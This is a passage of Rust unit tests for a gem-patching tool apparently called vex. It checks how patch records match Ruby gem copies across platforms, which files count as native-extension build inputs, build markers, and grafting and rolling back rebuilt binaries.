            after_hash: "a".repeat(64),
            mode: Some(FileMode::parse("0755").unwrap()),
        };
        for (path, info) in [
            ("lib/a", replaces(b"a directory there")),
            ("../../outside.rb", replaces(b"x")),
            ("script/absent", mode_only),
        ] {
            let record = with(path, info);
            assert_eq!(
                another_builds_record(&copy.gem_dir, linux, &record)
                    .await
                    .map(|a| a.file),
                Some(None),
                "{path}"
            );
        }
        // An added binary that holds the patch with a write bit its
        // entry does not grant is held as recorded.
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let held = copy.gem_dir.join("lib/a/3.4/a.bundle");
            std::fs::set_permissions(&held, std::fs::Permissions::from_mode(0o775)).unwrap();
            let loose = PatchFileInfo {
                before_hash: String::new(),
                after_hash: compute_git_sha256_from_bytes(PREBUILT),
                mode: Some(FileMode::parse("0755").unwrap()),
            };
            assert_eq!(told(with("lib/a/3.4/a.bundle", loose)).await, shared_only);
        }

        // Not asked: the copy's own record (`-gnu` or not is one
        // platform), the ruby-platform record, a dir with no gemspec to
        // name its build, and a package that is no gem.
        let own_binary = with("lib/a/3.4/a.bundle", replaces(b"an earlier patch"));
        assert_eq!(
            another_builds_record(&copy.gem_dir, own, &own_binary).await,
            None
        );
        for ruby in ["pkg:gem/a@1", "pkg:gem/a@1?platform=ruby"] {
            assert_eq!(
                another_builds_record(&copy.gem_dir, ruby, &lacks).await,
                None
            );
        }
        let bare = tmp.path().join("gems/a-1-x86_64-linux");
        std::fs::create_dir_all(&bare).unwrap();
        assert_eq!(another_builds_record(&bare, own, &lacks).await, None);
        let pypi = "pkg:pypi/a@1?platform=x86_64-linux-gnu";
        assert_eq!(
            another_builds_record(&copy.gem_dir, pypi, &lacks).await,
            None
        );
    }

    /// A `java` gem that declares extensions is no JVM build of a gem: its
    /// record is read whole and classified like that of any gem RubyGems
    /// built, so a C source of it is a build input that needs a rebuild.
    #[tokio::test]
    async fn a_java_gem_that_builds_an_extension_is_not_read_file_by_file() {
        let tmp = tempfile::tempdir().unwrap();
        let home = tmp.path().join("jruby");
        let gem_dir = home.join("gems/a-1-java");
        std::fs::create_dir_all(gem_dir.join("ext/a")).unwrap();
        std::fs::write(gem_dir.join("ext/a/a.c"), b"int a;").unwrap();
        std::fs::create_dir_all(home.join("specifications")).unwrap();
        std::fs::write(
            home.join("specifications/a-1-java.gemspec"),
            "Gem::Specification.new do |s|\n  s.name = \"a\".freeze\n  \
             s.version = \"1\".freeze\n  s.platform = \"java\".freeze\n  \
             s.require_paths = [\"lib\".freeze]\n  \
             s.extensions = [\"ext/a/extconf.rb\".freeze]\nend\n",
        )
        .unwrap();
        let record: HashMap<String, PatchFileInfo> = [
            ("ext/a/a.c".to_string(), info(&"2".repeat(64))),
            ("lib/a/gone.rb".to_string(), info(&"3".repeat(64))),
        ]
        .into();
        let gem = InstalledGem::at(&gem_dir).await;
        assert!(gem.jvm().is_none());
        let purl = "pkg:gem/a@1?platform=ruby";
        assert_eq!(*gem.record_files(purl, &record).await, record);
        assert_eq!(rollback_files(&gem_dir, purl, &record).await, record);
        let scope = gem.scope(purl, &record);
        assert!(scope.builds_extensions);
        assert_eq!(scope.inputs, ["ext/a/a.c"]);
        // No marker: the extension was not built from the patched source.
        assert_eq!(
            gem.verify_native_build(purl, &record).await,
            Err(NOT_REBUILT_REASON.to_string())
        );
    }

    /// `apply` on a JVM copy that takes no file of a record writes nothing
    /// and says what that means in a typed caveat: the code is not in
    /// that build (a patch of the C build alone, which leaves nothing to
    /// do), or the record changes sources of the jars and the patch is
    /// incomplete. Neither starts a Ruby or reads a blob.
    #[tokio::test]
    async fn a_jvm_copy_with_nothing_to_write_says_what_that_means() {
        let tmp = tempfile::tempdir().unwrap();
        let copy = jvm_gem(&tmp.path().join("jruby"));
        let blobs = tmp.path().join("blobs");
        let added = PatchFileInfo {
            before_hash: String::new(),
            after_hash: "5".repeat(64),
            mode: None,
        };
        let apply = |purl: &'static str, record: HashMap<String, PatchFileInfo>, rebuild: bool| {
            let (copy, blobs, cwd) = (copy.clone(), blobs.clone(), tmp.path().to_path_buf());
            async move {
                apply_gem_package_patch(
                    crate::utils::repo_root::ReadScope::Workspace,
                    purl,
                    &copy.gem_dir,
                    &record,
                    &PatchSources::blobs_only(&blobs),
                    false,
                    MismatchPolicy::Strict,
                    &RubyEnv {
                        cwd,
                        rebuild,
                        offline: true,
                        progress: None,
                    },
                    None,
                )
                .await
            }
        };
        let ruby_purl = "pkg:gem/a@1?platform=ruby";
        let c_only: HashMap<String, PatchFileInfo> =
            [("patches/lib/0001.patch".to_string(), added.clone())].into();

        let applied = apply(ruby_purl, c_only.clone(), true).await;
        assert!(applied.result.success, "{:?}", applied.result.error);
        assert!(applied.result.files_verified.is_empty());
        assert!(applied.result.files_patched.is_empty());
        assert_eq!(applied.result.error, None);
        assert_eq!(applied.warning, None);
        let Some(GemCaveat::NotInBuild(detail)) = applied.caveat else {
            panic!("no not-in-build caveat: {:?}", applied.caveat);
        };
        assert!(
            detail.contains(
                "none of the patch's files are part of the JRuby build of this gem (a-1-java)"
            ),
            "{detail}"
        );

        // A Java source the copy does not ship: the jars may hold it. The
        // patch is incomplete, and it is whoever compiles: the flag that
        // leaves compiling to the caller leaves nothing to compile here.
        let java_only: HashMap<String, PatchFileInfo> =
            [("ext/java/a/Gone.java".to_string(), info(&"7".repeat(64)))].into();
        for rebuild in [true, false] {
            let applied = apply(ruby_purl, java_only.clone(), rebuild).await;
            // The result is not a failure: nothing here undoes anything.
            assert!(applied.result.success, "rebuild={rebuild}");
            assert_eq!(applied.result.error, None);
            let Some(GemCaveat::Incomplete(detail)) = applied.caveat else {
                panic!("no incomplete caveat: {:?}", applied.caveat);
            };
            assert!(
                detail.contains(JARS_NOT_REBUILT) && detail.contains("Nothing was written"),
                "{detail}"
            );
            // The warning says the same, after the purl.
            assert_eq!(
                applied.warning,
                Some((
                    NOT_REBUILT_REASON.to_string(),
                    format!("{ruby_purl}: {detail}")
                ))
            );
        }

        // The same record written for the copy's own platform is applied
        // strictly: the file it adds is to be written, and with no blob to
        // write it from, that fails. It carries no caveat.
        let applied = apply("pkg:gem/a@1?platform=java", c_only, true).await;
        assert!(!applied.result.success);
        assert_eq!(applied.caveat, None);
    }

    /// The text of an incomplete patch says that the files were written,
    /// which sources are in no compiled code and why, and carries no purl:
    /// the caller puts it after one (the warning, the `Error:` line) or
    /// beside one (the event). A dry run says what `apply` would leave.
    #[test]
    fn the_incomplete_text_says_what_was_written_and_what_is_not_in_effect() {
        let wet = not_compiled_detail("ext/a/a.c", "the build read none of it", false);
        assert!(
            wet.starts_with("the patch's files were written, but its native-extension sources (ext/a/a.c) are not in the compiled code this install runs: the build read none of it."),
            "{wet}"
        );
        assert!(wet.contains("vex does not attest the patch"), "{wet}");
        let dry = not_compiled_detail("ext/a/a.c", "the build read none of it", true);
        assert!(
            dry.starts_with("dry run: apply would write the patch's files, but"),
            "{dry}"
        );
        assert!(dry.contains("would not be in the compiled code"), "{dry}");
        let applied = GemApplied::incomplete(
            untouched_result("pkg:gem/a@1", Path::new("/h/gems/a-1"), None),
            "pkg:gem/a@1",
            wet.clone(),
        );
        assert!(applied.result.success);
        assert_eq!(applied.caveat, Some(GemCaveat::Incomplete(wet.clone())));
        assert_eq!(
            applied.warning,
            Some((
                NOT_REBUILT_REASON.to_string(),
                format!("pkg:gem/a@1: {wet}")
            ))
        );
    }

    /// A build system's manifest is an input wherever it sits, and a gem
    /// that requires from its root says nothing about any file.
    #[test]
    fn classify_native_gem_edges() {
        let facts = built_gem(&["ext/a/extconf.rb"]);
        let scope = classify(
            &facts,
            &files(&["CMakeLists.txt", "NOTES.txt", "Rakefile", "lib/a.rb"]),
        );
        assert_eq!(scope.inputs, ["CMakeLists.txt", "Rakefile"]);
        // Requiring from the root does not make a data file plain; a Ruby
        // file there is still Ruby's to load as it is.
        let rooted = SpecFacts {
            require_paths: vec![".".to_string()],
            ..built_gem(&["ext/a/extconf.rb"])
        };
        assert_eq!(
            classify(&rooted, &files(&["a.rb", "tables.dat"])).inputs,
            ["tables.dat"]
        );
    }

    /// passenger keeps Ruby it runs outside its require path, and its one
    /// extension's script in a dir of its own: a record that changes only
    /// such Ruby, a type signature, a rake task or a test needs no
    /// compiler. What the build reads and compiles is still an input.
    #[test]
    fn classify_runtime_ruby_outside_the_require_paths() {
        let passenger = SpecFacts {
            extensions: ExtensionDecl {
                declared: true,
                entries: vec!["src/helper-scripts/download_binaries/extconf.rb".to_string()],
            },
            require_paths: vec!["src/ruby_supportlib".to_string()],
            ..SpecFacts::default()
        };
        let plain = [
            "src/helper-scripts/rack-loader.rb",
            "src/helper-scripts/prespawn",
            "src/ruby_supportlib/phusion_passenger/loader_shared_helpers.rb",
            "sig/passenger.rbs",
            "tasks/build.rake",
            "build/support/general.rb",
            "t/helper.rb",
            "t/fixtures/app.json",
            "passenger.gemspec",
            "config.ru",
        ];
        let built = [
            "Rakefile",
            "src/agent/Core/Config.h",
            "src/cxx_supportlib/oxt/thread.cpp",
            "src/helper-scripts/download_binaries/extconf.rb",
            "src/helper-scripts/download_binaries/helper.rb",
            "src/ruby_native_extension/extconf.rb",
            "src/schema.yml",
        ];
        let all: Vec<&str> = plain.iter().chain(&built).copied().collect();
        let scope = classify(&passenger, &files(&all));
        // An extension-less file in a dir nothing vouches for (`prespawn`)
        // is not known to be Ruby: it stays an input.
        let mut expected: Vec<&str> = built.to_vec();
        expected.push("src/helper-scripts/prespawn");
        expected.sort();
        assert_eq!(scope.inputs, expected);
        let ruby_only = classify(
            &passenger,
            &files(&["src/helper-scripts/rack-loader.rb", "sig/passenger.rbs"]),
        );
        assert!(ruby_only.inputs.is_empty(), "{:?}", ruby_only.inputs);

        // A gem whose extension rake builds: its rake files are the build.
        for script in ["ext/Rakefile", "ext/a/mkrf_conf.rb"] {
            let raked = built_gem(&[script]);
            let scope = classify(
                &raked,
                &files(&[
                    "tasks/compile.rake",
                    "lib/a.rb",
                    "sig/a.rbs",
                    "support/gen.rb",
                ]),
            );
            assert_eq!(scope.inputs, ["tasks/compile.rake"], "{script}");
        }
        let made = built_gem(&["ext/a/extconf.rb"]);
        assert!(classify(&made, &files(&["tasks/compile.rake"]))
            .inputs
            .is_empty());
    }

    /// A copy an earlier release rebuilt has a marker that lists the
    /// sources that release took for build inputs. A record whose scope is
    /// wider now (a libxml2 patch file beside a C source) is not attested
    /// by it: `apply` rebuilds, and the new marker lists them all.
    #[test]
    fn a_marker_with_fewer_sources_than_the_scope_attests_nothing() {
        let tmp = tempfile::tempdir().unwrap();
        let home = tmp.path();
        let copy = installed_gem(home, "lib");
        let ext = home.join("extensions/p/3.4.0/a-1/a");
        std::fs::create_dir_all(&ext).unwrap();
        std::fs::write(ext.join("a.so"), b"built").unwrap();
        let hash = compute_git_sha256_from_bytes(b"built");
        let after = "c".repeat(64);
        let record: HashMap<String, PatchFileInfo> = [
            ("ext/a/a.c".to_string(), info(&after)),
            ("patches/0100-fix.patch".to_string(), info(&after)),
        ]
        .into();
        let facts = built_gem(&["ext/a/extconf.rb"]);
        let scope = classify(&facts, &record);
        assert_eq!(scope.inputs, ["ext/a/a.c", "patches/0100-fix.patch"]);
        // What 5.1.0 recorded: the C source alone.
        let narrow = BuildMarker {
            schema: MARKER_SCHEMA,
            sources: [("ext/a/a.c".to_string(), after.clone())].into(),
            extension_dir: "extensions/p/3.4.0/a-1".into(),
            ext_artifacts: [("a/a.so".to_string(), hash)].into(),
            ..BuildMarker::default()
        };
        assert!(!marker_holds(&narrow, &copy, &scope, &record));
        let full = BuildMarker {
            sources: [
                ("ext/a/a.c".to_string(), after.clone()),
                ("patches/0100-fix.patch".to_string(), after),
            ]
            .into(),
            ..narrow.clone()
        };
        assert!(marker_holds(&full, &copy, &scope, &record));
    }

    /// The platform is the dir name's suffix after `<name>-<version>`, or
    /// what the gemspec assigns; the release names the archive.
    #[test]
    fn spec_facts_read_the_release_and_platform() {
        let ruby = SpecFacts::of(
            &to_ruby("ruby-prof", None, &["ext/a/extconf.rb"]),
            "ruby-prof-1.18.3",
        );
        assert_eq!(ruby.platform, None);
        assert_eq!(
            ruby.release.as_ref().map(GemId::full_name).as_deref(),
            Some("ruby-prof-1.18.3")
        );
        assert!(ruby.extensions.declared);
        assert_eq!(ruby.require_paths, ["lib"]);

        // The gemspec's own spelling of the platform may differ from the
        // dir's (an older RubyGems drops `-gnu`): the dir names the archive.
        let linux = SpecFacts::of(
            &to_ruby("nokogiri", Some("x86_64-linux-gnu"), &[]),
            "nokogiri-1.18.3-x86_64-linux",
        );
        assert_eq!(linux.platform.as_deref(), Some("x86_64-linux"));
        assert_eq!(
            linux.release.as_ref().map(GemId::full_name).as_deref(),
            Some("nokogiri-1.18.3-x86_64-linux")
        );

        // A dir that is not this gemspec's release: the assigned platform
        // still marks a platform gem, and there is no archive to name.
        let moved = SpecFacts::of(&to_ruby("nokogiri", Some("java"), &[]), "something-else");
        assert_eq!(moved.platform.as_deref(), Some("java"));
        assert_eq!(moved.release, None);
        // `nokogiri-1.18.30` is not `nokogiri-1.18.3` plus a platform.
        let longer = SpecFacts::of(&to_ruby("nokogiri", None, &[]), "nokogiri-1.18.30");
        assert_eq!((longer.platform, longer.release), (None, None));
        // `s.platform = Gem::Platform::RUBY` assigns no string.
        let explicit = "Gem::Specification.new do |s|\n  s.name = \"a\"\n  s.version = \"1\"\n  \
                        s.platform = Gem::Platform::RUBY\nend\n";
        assert_eq!(SpecFacts::of(explicit, "a-1").platform, None);
    }

    #[test]
    fn ruby_facts_parse() {
        let facts = parse_ruby_facts(
            "noise\nsp_extensions_dir\t/h/extensions/arm64-darwin-25/3.4.0\n\
             sp_ruby\t3.4.10\t4.0.15\tbundle\tarm64-darwin-25\tyes\n",
        )
        .unwrap();
        assert_eq!(facts.minor().as_deref(), Some("3.4"));
        assert_eq!(facts.dlext, "bundle");
        assert_eq!(facts.runs_platform, Some(true));
        assert_eq!(facts.versions().ruby.as_deref(), Some("3.4.10"));
        let unasked = parse_ruby_facts("sp_ruby\t3.3.0\t3.5.3\tso\tx86_64-linux\t\n").unwrap();
        assert_eq!(unasked.runs_platform, None);
        let other = parse_ruby_facts("sp_ruby\t3.3.0\t3.5.3\tso\tx86_64-linux\tno\n").unwrap();
        assert_eq!(other.runs_platform, Some(false));
        for unreadable in ["", "sp_ruby\t3.4.10\n", "sp_extensions_dir\t/x\n"] {
            assert_eq!(parse_ruby_facts(unreadable), None, "{unreadable:?}");
        }
        assert_eq!(
            tagged_lines(
                "sp_missing\ta\t~> 1.0\nx\nsp_missing\tb\t>= 0,< 2\n",
                "sp_missing"
            ),
            [vec!["a", "~> 1.0"], vec!["b", ">= 0,< 2"]]
        );
        assert_eq!(
            abi_of_home(Path::new("/p/vendor/bundle/ruby/3.4.0")).as_deref(),
            Some("3.4.0")
        );
        assert_eq!(abi_of_home(Path::new("/opt/gems")), None);
    }

    // ── a precompiled copy ──────────────────────────────────────────────

    const PREBUILT: &[u8] = b"\xcf\xfa\xed\xfe prebuilt";

    /// The gemspec says which platform's record a copy is of, whatever
    /// its files hold. With no gemspec, or one for another gem, nothing
    /// says.
    #[tokio::test]
    async fn copy_is_of_the_platform_its_gemspec_names() {
        let ruby = "pkg:gem/a@1?platform=ruby";
        let bare = "pkg:gem/a@1";
        let darwin = "pkg:gem/a@1?platform=arm64-darwin";
        let linux = "pkg:gem/a@1?platform=x86_64-linux";

        // A platform gem's copy is of its own platform's record alone:
        // the ruby-platform record is matched to it by files, never here.
        let tmp = tempfile::tempdir().unwrap();
        let copy = precompiled_gem(tmp.path());
        let dir = copy.gem_dir.as_path();
        assert!(copy_is_of_record_platform(dir, darwin).await);
        assert!(!copy_is_of_record_platform(dir, linux).await);
        assert!(!copy_is_of_record_platform(dir, ruby).await);
        assert!(!copy_is_of_record_platform(dir, bare).await);

        // A ruby-platform copy.
        let spec = |name: &str| {
            format!(
                "Gem::Specification.new do |s|\n  s.name = \"{name}\".freeze\n  \
                 s.version = \"1\".freeze\nend\n"
            )
        };
        let home = tmp.path().join("plain");
        let dir = home.join("gems/a-1");
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::create_dir_all(home.join("specifications")).unwrap();
        // No gemspec yet: nothing says which distribution the dir is.
        assert!(!copy_is_of_record_platform(&dir, ruby).await);
        // A gemspec for another gem than the dir says nothing either.
        std::fs::write(home.join("specifications/a-1.gemspec"), spec("b")).unwrap();
        assert!(!copy_is_of_record_platform(&dir, ruby).await);
        std::fs::write(home.join("specifications/a-1.gemspec"), spec("a")).unwrap();
        assert!(copy_is_of_record_platform(&dir, ruby).await);
        assert!(copy_is_of_record_platform(&dir, bare).await);
        assert!(!copy_is_of_record_platform(&dir, linux).await);
        // A dir outside a `gems/` dir is no RubyGems install.
        assert!(!copy_is_of_record_platform(tmp.path(), ruby).await);
    }

    /// A record that names a platform is another gem's than a copy whose
    /// gemspec says it is the `ruby` platform's or a different platform's.
    /// `-gnu` is one platform with its plain spelling; musl is not glibc.
    /// With no gemspec nothing says, and the files decide.
    #[tokio::test]
    async fn record_of_another_platform_is_not_the_copys() {
        let record = |platform: &str| format!("pkg:gem/a@1?platform={platform}");
        let tmp = tempfile::tempdir().unwrap();
        let install = |platform: Option<&str>| {
            let full_name = match platform {
                Some(platform) => format!("a-1-{platform}"),
                None => "a-1".to_string(),
            };
            let home = tmp.path().join(platform.unwrap_or("ruby"));
            let dir = home.join("gems").join(&full_name);
            std::fs::create_dir_all(&dir).unwrap();
            std::fs::create_dir_all(home.join("specifications")).unwrap();
            std::fs::write(
                home.join("specifications")
                    .join(format!("{full_name}.gemspec")),
                "Gem::Specification.new do |s|\n  s.name = \"a\".freeze\n  \
                 s.version = \"1\".freeze\nend\n",
            )
            .unwrap();
            dir
        };

        // A build of the source gem: every platform's record is another's.
        let ruby = install(None);
        for platform in ["x86_64-linux", "x86_64-linux-gnu", "arm64-darwin", "java"] {
            assert!(
                record_is_of_another_platform(&ruby, &record(platform)).await,
                "{platform}"
            );
        }
        assert!(!record_is_of_another_platform(&ruby, "pkg:gem/a@1").await);
        assert!(!record_is_of_another_platform(&ruby, &record("ruby")).await);

        // A platform gem's copy: its own platform's record is its own, in
        // either spelling of glibc Linux.
        let linux = install(Some("x86_64-linux"));
        assert!(!record_is_of_another_platform(&linux, &record("x86_64-linux")).await);
        assert!(!record_is_of_another_platform(&linux, &record("x86_64-linux-gnu")).await);
        assert!(record_is_of_another_platform(&linux, &record("x86_64-linux-musl")).await);
        assert!(record_is_of_another_platform(&linux, &record("aarch64-linux")).await);
        assert!(record_is_of_another_platform(&linux, &record("java")).await);
        // The ruby-platform record is matched to it by its files.
        assert!(!record_is_of_another_platform(&linux, "pkg:gem/a@1").await);

        let musl = install(Some("x86_64-linux-musl"));
        assert!(record_is_of_another_platform(&musl, &record("x86_64-linux")).await);
        assert!(record_is_of_another_platform(&musl, &record("x86_64-linux-gnu")).await);
        assert!(!record_is_of_another_platform(&musl, &record("x86_64-linux-musl")).await);

        let java = install(Some("java"));
        assert!(!record_is_of_another_platform(&java, &record("java")).await);
        assert!(record_is_of_another_platform(&java, &record("x86_64-linux")).await);

        // Nothing says which gem the dir is: no gemspec, a dir that is no
        // RubyGems install, a record of another ecosystem.
        let bare = tmp.path().join("bare/gems/a-1");
        std::fs::create_dir_all(&bare).unwrap();
        assert!(!record_is_of_another_platform(&bare, &record("java")).await);
        assert!(!record_is_of_another_platform(tmp.path(), &record("java")).await);
        assert!(
            !record_is_of_another_platform(&ruby, "pkg:pypi/a@1?artifact_id=a-1-py3-none-any.whl")
                .await
        );
    }

    /// A `ruby`-platform copy's own record is the ruby-platform one, as
    /// a platform gem's is the one that names its platform: the builds of
    /// a version share their Ruby sources, so a file alone matches such a
    /// copy to every record of the fix (#2545).
    #[tokio::test]
    async fn ruby_copy_takes_the_ruby_record_of_its_version() {
        let ruby = "pkg:gem/a@1?platform=ruby";
        let bare = "pkg:gem/a@1";
        let darwin = "pkg:gem/a@1?platform=arm64-darwin";
        let linux = "pkg:gem/a@1?platform=x86_64-linux";

        let tmp = tempfile::tempdir().unwrap();
        let home = tmp.path().join("plain");
        let dir = home.join("gems/a-1");
        std::fs::create_dir_all(dir.join("lib")).unwrap();
        std::fs::create_dir_all(home.join("specifications")).unwrap();
        std::fs::write(dir.join("lib/a.rb"), b"module A; end\n").unwrap();
        let before = compute_file_git_sha256_sync(&dir.join("lib/a.rb")).unwrap();
        let record: HashMap<String, PatchFileInfo> = HashMap::from([(
            "lib/a.rb".to_string(),
            PatchFileInfo {
                before_hash: before,
                after_hash: "9".repeat(64),
                mode: None,
            },
        )]);
        let variants = [(darwin, &record), (ruby, &record), (linux, &record)];
        let select = || crate::patch::apply::select_installed_variants(&dir, &variants);

        // No gemspec: nothing says which build the dir is, and every
        // record whose file matches is kept.
        assert!(own_platform_records(&dir, [darwin, ruby, linux])
            .await
            .is_empty());
        assert_eq!(select().await, [0, 1, 2]);

        std::fs::write(
            home.join("specifications/a-1.gemspec"),
            "Gem::Specification.new do |s|\n  s.name = \"a\".freeze\n  \
             s.version = \"1\".freeze\nend\n",
        )
        .unwrap();
        assert_eq!(
            own_platform_records(&dir, [darwin, ruby, linux]).await,
            [ruby]
        );
        assert_eq!(own_platform_records(&dir, [darwin, bare]).await, [bare]);
        assert_eq!(select().await, [1]);

        // No ruby-platform record among them: none is the copy's own, and
        // each names a platform the gemspec says the copy is not, so none
        // is matched (`record_is_of_another_platform`).
        assert!(own_platform_records(&dir, [darwin, linux]).await.is_empty());
        let platforms = [(darwin, &record), (linux, &record)];
        assert!(
            crate::patch::apply::select_installed_variants(&dir, &platforms)
                .await
                .is_empty()
        );

        // An unqualified record beside `?platform=ruby`: both are the
        // ruby build's, and the platform records still are not.
        assert_eq!(
            own_platform_records(&dir, [bare, darwin, ruby, linux]).await,
            [bare, ruby]
        );
        let both = [
            (bare, &record),
            (darwin, &record),
            (ruby, &record),
            (linux, &record),
        ];
        assert_eq!(
            crate::patch::apply::select_installed_variants(&dir, &both).await,
            [0, 2]
        );
        // Only the records that match the copy are asked: a ruby-platform
        // record for other bytes is not one of them.
        let other: HashMap<String, PatchFileInfo> = HashMap::from([(
            "lib/a.rb".to_string(),
            PatchFileInfo {
                before_hash: "1".repeat(64),
                after_hash: "2".repeat(64),
                mode: None,
            },
        )]);
        let stale_bare = [(bare, &other), (darwin, &record), (ruby, &record)];
        assert_eq!(
            crate::patch::apply::select_installed_variants(&dir, &stale_bare).await,
            [2]
        );
    }

    /// A precompiled `a-1-arm64-darwin` copy in `home`, with a prebuilt
    /// binary for Ruby 3.3 and 3.4 in the rake-compiler layout.
    fn precompiled_gem(home: &Path) -> GemCopy {
        let gem_dir = home.join("gems/a-1-arm64-darwin");
        for minor in ["3.3", "3.4"] {
            let dir = gem_dir.join("lib/a").join(minor);
            std::fs::create_dir_all(&dir).unwrap();
            std::fs::write(dir.join("a.bundle"), PREBUILT).unwrap();
        }
        std::fs::create_dir_all(gem_dir.join("ext/a")).unwrap();
        std::fs::write(gem_dir.join("ext/a/a.c"), b"int a;").unwrap();
        std::fs::create_dir_all(home.join("specifications")).unwrap();
        std::fs::write(
            home.join("specifications/a-1-arm64-darwin.gemspec"),
            "Gem::Specification.new do |s|\n  s.name = \"a\".freeze\n  \
             s.version = \"1\".freeze\n  s.platform = \"arm64-darwin\".freeze\n  \
             s.require_paths = [\"lib\".freeze]\nend\n",
        )
        .unwrap();
        GemCopy::of(&gem_dir).unwrap()
    }

    fn probe_for(copy: &GemCopy, ruby_version: &str) -> Probe {
        Probe {
            ruby: PathBuf::from("/r"),
            gem_dir: copy.gem_dir.clone(),
            extension_dir: copy.home.join("extensions/p/3.4.0").join(&copy.full_name),
            require_path: "lib".to_string(),
            require_paths: vec!["lib".to_string()],
            lib_dir: copy.gem_dir.join("lib"),
            facts: Some(RubyFacts {
                ruby_version: ruby_version.to_string(),
                rubygems_version: "3.6.9".to_string(),
                dlext: "bundle".to_string(),
                platform: "arm64-darwin-25".to_string(),
                runs_platform: Some(true),
            }),
        }
    }

    /// A build of the source gem `a-1` in the stage home `stage`: its
    /// extension dir holds `rels`, each with the bytes `built`.
    fn staged_build(stage: &Path, rels: &[&str], built: &[u8]) -> StagedBuild {
        let label = "extensions/arm64-darwin-25/3.4.0/a-1".to_string();
        let extension_dir = stage.join(&label);
        let gem_dir = stage.join("gems/a-1");
        for rel in rels {
            for base in [&extension_dir, &gem_dir.join("lib")] {
                let path = base.join(rel);
                std::fs::create_dir_all(path.parent().unwrap()).unwrap();
                std::fs::write(path, built).unwrap();
            }
        }
        std::fs::write(extension_dir.join(BUILD_COMPLETE), b"").unwrap();
        std::fs::write(extension_dir.join("gem_make.out"), b"log").unwrap();
        StagedBuild {
            gem: StagedGem {
                gem_dir,
                spec_path: stage.join("specifications/a-1.gemspec"),
            },
            extension_dir,
            label,
        }
    }

    /// The build is matched to the binary the gem keeps for the building
    /// Ruby's minor; a single binary kept elsewhere is matched by name; no
    /// counterpart, or several, is refused.
    #[test]
    fn a_graft_replaces_the_binary_ruby_loads() {
        let tmp = tempfile::tempdir().unwrap();
        let copy = precompiled_gem(&tmp.path().join("home"));
        let staged = staged_build(&tmp.path().join("stage"), &["a/a.bundle", "a/a.rb"], b"new");

        let grafts = plan_graft(&copy, &probe_for(&copy, "3.4.10"), &staged).unwrap();
        assert_eq!(grafts.len(), 1, "only the loadable extension is grafted");
        assert_eq!(grafts[0].target, "lib/a/3.4/a.bundle");
        assert_eq!(grafts[0].staged, staged.extension_dir.join("a/a.bundle"));
        let older = plan_graft(&copy, &probe_for(&copy, "3.3.6"), &staged).unwrap();
        assert_eq!(older[0].target, "lib/a/3.3/a.bundle");

        // No binary for this Ruby, and two that share the name.
        let why = plan_graft(&copy, &probe_for(&copy, "3.5.0"), &staged).unwrap_err();
        assert!(why.contains("no prebuilt a.bundle for Ruby 3.5"), "{why}");
        assert!(
            why.contains("lib/a/3.3/a.bundle, lib/a/3.4/a.bundle"),
            "{why}"
        );

        // One binary, wherever the gem keeps it.
        std::fs::remove_dir_all(copy.gem_dir.join("lib/a/3.3")).unwrap();
        std::fs::rename(
            copy.gem_dir.join("lib/a/3.4/a.bundle"),
            copy.gem_dir.join("lib/a.bundle"),
        )
        .unwrap();
        let single = plan_graft(&copy, &probe_for(&copy, "3.5.0"), &staged).unwrap();
        assert_eq!(single[0].target, "lib/a.bundle");

        std::fs::remove_file(copy.gem_dir.join("lib/a.bundle")).unwrap();
        let why = plan_graft(&copy, &probe_for(&copy, "3.4.10"), &staged).unwrap_err();
        assert!(why.contains("no prebuilt a.bundle"), "{why}");

        // A build that left no loadable extension has nothing to graft.
        let empty = staged_build(&tmp.path().join("stage2"), &["a/a.rb"], b"new");
        let why = plan_graft(&copy, &probe_for(&copy, "3.4.10"), &empty).unwrap_err();
        assert!(why.contains("no .bundle extension"), "{why}");
    }

    /// A graft is attested like a rebuilt extension dir: only while the
    /// marker's sources are the record's and the replaced binary still has
    /// the built bytes. Rollback puts the prebuilt binary back, bytes and
    /// mode, and removes what the patch added to the copy.
    #[tokio::test]
    async fn a_grafted_copy_is_attested_and_rolled_back() {
        let tmp = tempfile::tempdir().unwrap();
        // A project's bundle path, as Bundler lays it out for Ruby 3.4.
        let home = tmp.path().join("vendor/bundle/ruby/3.4.0");
        let copy = precompiled_gem(&home);
        let target = copy.gem_dir.join("lib/a/3.4/a.bundle");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&target, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        let before_c = compute_git_sha256_from_bytes(b"int a;");
        let record: HashMap<String, PatchFileInfo> = [
            (
                "ext/a/a.c".to_string(),
                PatchFileInfo {
                    before_hash: before_c,
                    after_hash: "c".repeat(64),
                    mode: None,
                },
            ),
            // In the source gem alone: the precompiled copy never had it.
            (
                "patches/0001.patch".to_string(),
                PatchFileInfo {
                    before_hash: "b".repeat(64),
                    after_hash: "d".repeat(64),
                    mode: None,
                },
            ),
        ]
        .into();
        let gem = InstalledGem::at(&copy.gem_dir).await;
        assert!(gem.copy.is_some());
        let scope = gem.scope("pkg:gem/a@1", &record);
        assert_eq!(scope.inputs, ["ext/a/a.c", "patches/0001.patch"]);
        assert_eq!(scope.precompiled.as_deref(), Some("arm64-darwin"));
        assert_eq!(
            verify_native_build(&copy.gem_dir, "pkg:gem/a@1", &record).await,
            Err(NOT_REBUILT_REASON.to_string()),
            "patched sources over the prebuilt binary attest nothing"
        );

        // The copy takes the file it never shipped as an addition.
        let (installed, absent) = files_as_installed(&copy, &scope, &record).await;
        assert_eq!(absent, ["patches/0001.patch"]);
        assert_eq!(installed["patches/0001.patch"].before_hash, "");
        assert_eq!(installed["ext/a/a.c"], record["ext/a/a.c"]);

        let staged = staged_build(&tmp.path().join("stage"), &["a/a.bundle"], b"rebuilt");
        let grafts = plan_graft(&copy, &probe_for(&copy, "3.4.10"), &staged).unwrap();
        assert!(back_up_prebuilt(&copy, &grafts, &absent).unwrap());
        assert!(
            !back_up_prebuilt(&copy, &grafts, &["patches/0002.patch".to_string()]).unwrap(),
            "the original is backed up once"
        );
        graft_binaries(&copy, &scope, &record, &grafts).unwrap();
        assert_eq!(std::fs::read(&target).unwrap(), b"rebuilt");
        assert_eq!(
            std::fs::read(copy.gem_dir.join("lib/a/3.3/a.bundle")).unwrap(),
            PREBUILT,
            "another Ruby's binary is not this build's to replace"
        );
        let marker = read_marker_sync(&copy.gem_dir).unwrap();
        assert!(marker.grafted);
        assert_eq!(marker.schema, GRAFT_MARKER_SCHEMA);
        assert_eq!(
            marker.lib_artifacts.keys().collect::<Vec<_>>(),
            ["lib/a/3.4/a.bundle"]
        );
